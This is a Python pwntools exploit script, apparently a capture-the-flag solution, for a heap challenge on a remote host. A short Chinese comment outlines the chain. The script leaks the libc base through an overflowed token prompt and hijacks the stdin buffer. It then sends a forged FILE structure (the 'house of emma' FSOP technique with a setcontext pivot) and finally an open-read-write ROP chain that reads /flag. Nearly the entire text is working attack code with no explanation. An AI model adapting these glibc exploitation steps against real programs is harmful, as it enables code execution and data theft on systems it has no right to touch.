#!/usr/bin/env python3
# bph：任意地址写 00 -> 劫持 stdin 缓冲 -> FSOP(house of emma) -> ORW
from pwn import *
context.log_level = "debug"
context.terminal = ["wt.exe", "wsl"]

p = remote("47.93.103.116", 38953)
libc = ELF("./libc.so1.6")

def add(size, content):
    p.sendlineafter(b"Choice: ", b"1")
    p.sendlineafter(b"Size: ", str(size).encode())
    p.sendafter(b"Content: ", content)

# 1) 泄 libc（泄出的是 free）
p.sendafter(b" token: ", b"A" * 0x28)
p.recvuntil(b"A" * 0x28)
libc.address = u64(p.recv(6).ljust(8, b"\x00")) - 0xaddae
log.success("libc: " + hex(libc.address))

target = libc.address + 0x203918 + 1
stdin_offset = libc.address + 0x203900
stdout = libc.address + 0x2045c0

add(target, "")
sleep(1)
p.sendafter(b"Choice: ", p64(stdin_offset) * 3 + p64(stdin_offset + 0x18))
p.sendafter(b"Choice: ", p64(stdout) + p64(stdout + 0x100))

pop_rdi = libc.address + 0x10f78b
pop_rsi = libc.address + 0x110a7d
pop_rdx = libc.address + 0xb503c
setcontext = libc.sym["setcontext"]
_IO_wfile_jumps = libc.sym["_IO_wfile_jumps"]

payload  = b"/flag\x00\x00\x00" + p64(0) + p64(0)
payload += p64(setcontext + 61) + p64(stdout)
payload  = payload.ljust(0x68, b"\x00") + p64(stdout)
payload += p64(0) + p64(stdout)
payload  = payload.ljust(0x88, b"\x00")
payload += p64(stdout + 0x8) + p64(0x200)
payload  = payload.ljust(0xa0, b"\x00")
payload += p64(stdout) + p64(setcontext + 294) + p64(libc.sym["read"])
payload  = payload.ljust(0xd8, b"\x00")
payload += p64(_IO_wfile_jumps + 0x10) + p64(stdout)

orw  = p64(pop_rdi) + p64(stdout + 0x98) + p64(pop_rsi) + p64(0) + p64(libc.sym["open"])
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(stdout + 500)
orw += p64(pop_rdx) + p64(0x50) * 5 + p64(libc.sym["read"])
orw += p64(pop_rdi) + p64(1) + p64(libc.sym["write"])
orw += b"/flag\x00\x00\x00"

sleep(6); p.sendline(payload)
sleep(6); p.sendline(orw)
p.interactive()
